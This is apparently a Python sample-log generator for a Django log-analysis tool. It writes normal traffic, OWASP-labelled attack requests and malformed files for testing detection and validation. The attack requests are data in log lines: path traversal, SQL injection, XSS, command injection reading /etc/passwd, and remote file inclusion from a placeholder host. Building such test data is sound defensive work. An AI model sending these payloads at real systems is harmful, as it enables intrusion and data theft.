"""
Sample log generator: normal traffic, attack traffic for all six OWASP categories, and bad files
for the validation gatekeeper. Output is deterministic for a given (shift, date, seed).

All addresses are from documentation ranges (203.0.113.0/24, 198.51.100.0/24, 192.0.2.0/24).
The attack payloads are plain text in log files; nothing here sends traffic anywhere.
"""
import csv
import io
import random
from dataclasses import dataclass
from datetime import timedelta
from pathlib import Path
from typing import Optional

from django.utils import timezone

from shifts import services as shift_services

from .parser import CSV_HEADER

NORMAL_IPS = [f"203.0.113.{i}" for i in range(10, 22)] + [f"198.51.100.{i}" for i in range(10, 16)]
NORMAL_PATHS = ["/", "/index.html", "/products", "/about", "/contact", "/static/app.css", "/static/app.js",
                "/images/logo.png", "/blog/welcome", "/pricing", "/faq", "/support"]
NORMAL_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/120.0",
              "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5) Safari/605.1.15",
              "Mozilla/5.0 (X11; Linux x86_64) Chrome/119.0 Safari/537.36"]
GAP_MINUTES = 90


@dataclass
class Rec:
    ip: str
    ts: object
    method: str = "GET"
    uri: str = "/"
    status: int = 200
    nbytes: int = 512
    ua: str = NORMAL_UAS[0]
    referrer: str = "-"
    protocol: str = "HTTP/1.1"
    raw_request: Optional[str] = None      # overrides the request line (malformed requests)


@dataclass
class Item:
    ts: object
    combined: str
    row: list


def _combined(r: Rec) -> str:
    ts = timezone.localtime(r.ts).strftime("%d/%b/%Y:%H:%M:%S %z")
    req = r.raw_request if r.raw_request is not None else f"{r.method} {r.uri} {r.protocol}"
    return f'{r.ip} - - [{ts}] "{req}" {r.status} {r.nbytes} "{r.referrer}" "{r.ua}"'


def _row(r: Rec) -> list:
    return [r.ip, timezone.localtime(r.ts).isoformat(), r.method, r.uri, r.protocol,
            str(r.status), str(r.nbytes), r.referrer, r.ua]


def _item(r: Rec) -> Item:
    return Item(r.ts, _combined(r), _row(r))


def normal_records(start, end, rng):
    """Clean traffic: 1-3 requests every minute across the window, no attacks, no gaps."""
    out = []
    for m in range(int((end - start).total_seconds() // 60)):
        for _ in range(rng.randint(1, 3)):
            ts = start + timedelta(minutes=m, seconds=rng.randint(0, 59))
            if ts >= end:
                continue
            ip = rng.choice(NORMAL_IPS)
            if rng.random() < 0.03:
                out.append(Rec(ip, ts, uri="/old-page", status=404, nbytes=162, ua=rng.choice(NORMAL_UAS)))
            elif rng.random() < 0.05:
                out.append(Rec(ip, ts, method="POST", uri="/contact", status=302, nbytes=0, ua=rng.choice(NORMAL_UAS)))
            else:
                status = rng.choices([200, 304], weights=[92, 8])[0]
                out.append(Rec(ip, ts, uri=rng.choice(NORMAL_PATHS), status=status,
                               nbytes=rng.randint(200, 50000), ua=rng.choice(NORMAL_UAS)))
    return out


def attack_items(start, end, rng):
    """Attack traffic covering all six categories. Attacks avoid the mid-shift gap window."""
    total = int((end - start).total_seconds())

    def T(frac, sec=0):
        return start + timedelta(seconds=int(frac * total) + sec)

    recs = []
    a = "192.0.2."
    # A01 Broken Access Control
    recs += [Rec(a + "1", T(.05), uri="/download?file=../../../../etc/hosts", status=404),
             Rec(a + "1", T(.05, 5), uri="/download?file=%2e%2e%2f%2e%2e%2fsecret.txt", status=404),
             Rec(a + "2", T(.06), uri="/admin/", status=200),
             Rec(a + "2", T(.06, 4), uri="/backup/db.sql", status=200),
             Rec(a + "2", T(.06, 8), uri="/.git/", status=200),
             Rec(a + "3", T(.07), uri="/internal/reports", status=403)]
    recs += [Rec(a + "4", T(.08, 2 * i), uri=f"/api/users/{i}", status=200) for i in range(1, 26)]   # enumeration
    # A02 Security Misconfiguration
    for i, path in enumerate(["/.env", "/phpinfo.php", "/server-status", "/.git/config", "/web.config",
                              "/actuator/health"]):
        recs.append(Rec(a + "5", T(.10, 3 * i), uri=path, status=404))
    recs += [Rec(a + "5", T(.10, 30), uri="/uploads/?C=M;O=A", status=200),
             Rec(a + "6", T(.11), uri="/", ua="sqlmap/1.7.2#stable (https://sqlmap.org)"),
             Rec(a + "6", T(.11, 3), uri="/", ua="Mozilla/5.00 (Nikto/2.1.6)")]
    # A05 Injection
    recs += [Rec(a + "7", T(.15), uri="/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users"),
             Rec(a + "7", T(.15, 4), uri="/login?user=admin%27%20OR%201%3D1--"),
             Rec(a + "7", T(.15, 8), uri="/products?id=1;SELECT%20SLEEP(5)"),
             Rec(a + "7", T(.15, 12), uri="/products?q=(select*from%20information_schema.tables)"),
             Rec(a + "8", T(.17), uri="/search?q=%3Cscript%3Ealert(1)%3C/script%3E"),
             Rec(a + "8", T(.17, 4), uri="/search?q=<img+src=x+onerror=alert(1)>"),
             Rec(a + "8", T(.17, 8), uri="/redirect?u=javascript:alert(1)"),
             Rec(a + "9", T(.19), uri="/ping?host=127.0.0.1;+cat+/etc/passwd"),
             Rec(a + "9", T(.19, 4), uri="/ping?host=127.0.0.1|whoami"),
             Rec(a + "9", T(.19, 8), uri="/index.php?page=php://filter/convert.base64-encode/resource=index"),
             Rec(a + "9", T(.19, 12), uri="/index.php?page=http://evil.example/shell.txt")]
    # A07 Authentication Failures: brute force on /login, credential stuffing on /wp-login.php (403)
    recs += [Rec(a + "20", T(.62, 15 * i), method="POST", uri="/login", status=401, nbytes=90) for i in range(8)]
    recs += [Rec(a + "21", T(.64, 12 * i), method="POST", uri="/wp-login.php", status=403, nbytes=90)
             for i in range(6)]
    # A10 Mishandling of Exceptional Conditions
    recs += [Rec(a + "30", T(.70, 5 * i), uri="/api/orders", status=500, nbytes=300) for i in range(12)]
    recs += [Rec(a + "31", T(.75, 3 * i), uri=f"/wp-content/probe{i}.php", status=404, nbytes=162) for i in range(25)]
    recs += [Rec(a + "32", T(.80), uri="/search?q=" + "A" * 2100, status=414, nbytes=0),
             Rec(a + "33", T(.82), method="GARBAGE", uri="\\x16\\x03\\x01", protocol="", status=400,
                 nbytes=0, raw_request="GARBAGE \\x16\\x03\\x01")]
    items = [_item(r) for r in recs]
    # A09: entries missing IP / timestamp / status, plus plainly corrupted lines (counted as malformed)
    stamp = timezone.localtime(T(.90)).strftime("%d/%b/%Y:%H:%M:%S %z")
    iso = timezone.localtime(T(.90)).isoformat()
    ua = NORMAL_UAS[0]
    items += [
        Item(T(.90), f' - - [{stamp}] "GET /x HTTP/1.1" 200 5 "-" "{ua}"',
             ["", iso, "GET", "/x", "HTTP/1.1", "200", "5", "-", ua]),
        Item(T(.90, 5), f'203.0.113.10 - - [] "GET /x HTTP/1.1" 200 5 "-" "{ua}"',
             ["203.0.113.10", "", "GET", "/x", "HTTP/1.1", "200", "5", "-", ua]),
        Item(T(.90, 10), f'203.0.113.10 - - [{stamp}] "GET /x HTTP/1.1" - 5 "-" "{ua}"',
             ["203.0.113.10", iso, "GET", "/x", "HTTP/1.1", "", "5", "-", ua]),
    ]
    items += [Item(T(.91, i), f"### corrupted entry {i} ###", ["garbage", "row"]) for i in range(3)]
    return items


def make_attack_file(start, end, rng):
    """Normal traffic with a 90-minute hole in the middle, plus the attack items."""
    gap_start = start + (end - start) * 0.35
    gap_end = gap_start + timedelta(minutes=GAP_MINUTES)
    base = [r for r in normal_records(start, end, rng) if not (gap_start <= r.ts < gap_end)]
    items = [_item(r) for r in base] + attack_items(start, end, rng)
    return sorted(items, key=lambda i: i.ts)


def render_combined(items) -> bytes:
    return ("\n".join(i.combined for i in items) + "\n").encode("utf-8")


def render_csv(items) -> bytes:
    buf = io.StringIO()
    w = csv.writer(buf, lineterminator="\n")
    w.writerow(CSV_HEADER)
    for i in items:
        w.writerow(i.row)
    return buf.getvalue().encode("utf-8")


def bad_files(start, end, rng) -> dict:
    """Files the gatekeeper must reject, keyed by file name."""
    normal = [_item(r) for r in normal_records(start, end, rng)]
    good = render_combined(normal)
    line = (normal[0].combined + "\n").encode()
    over = line * ((10 * 1024 * 1024) // len(line) + 2)                    # > 10 MB of valid-looking lines
    old = [_item(Rec(r.ip, r.ts - timedelta(days=3), r.method, r.uri, r.status, r.nbytes, r.ua))
           for r in normal_records(start, end, rng)[:60]]
    corrupted = "\n".join([normal[0].combined, normal[1].combined, normal[2].combined]
                          + [f"@@ corrupted block {i} \x01\x02 ##" for i in range(40)]) + "\n"
    return {
        "empty.log": b"",
        "wrong_extension.pdf": good,
        "over_10mb.log": over,
        "outdated_timestamps.log": render_combined(old),
        "corrupted.log": corrupted.encode("utf-8"),
        "not_utf8.log": b"\xff\xfe\xfa\xfb not valid utf-8 \xc3\x28",
    }


def write_samples(out_dir, shift_code, shift_date, seed=42) -> dict:
    """Write every sample file under out_dir. Returns {relative name: Path}."""
    out = Path(out_dir)
    (out / "bad").mkdir(parents=True, exist_ok=True)
    start, end = shift_services.shift_window(shift_code, shift_date)
    written = {}

    def put(rel, data):
        p = out / rel
        p.write_bytes(data)
        written[rel] = p

    normal = [_item(r) for r in normal_records(start, end, random.Random(seed))]
    put("normal_traffic.log", render_combined(normal))
    put("normal_traffic.csv", render_csv(normal))
    attack = make_attack_file(start, end, random.Random(seed + 1))
    put("attack_traffic.log", render_combined(attack))
    put("attack_traffic.csv", render_csv(attack))
    short_end = start + (end - start) * 0.3                                  # covers only 30% of the shift
    short = [_item(r) for r in normal_records(start, short_end, random.Random(seed + 2))]
    put("attack_low_coverage.log", render_combined(short))
    for name, data in bad_files(start, end, random.Random(seed + 3)).items():
        put(f"bad/{name}", data)
    return written


def last_ended_shift(now=None):
    """(code, date) of the most recently finished shift (its upload deadline is end + window)."""
    now = now or timezone.now()
    code, d = shift_services.occurrence_at(now)
    start, _ = shift_services.shift_window(code, d)
    return shift_services.occurrence_at(start - timedelta(seconds=1))
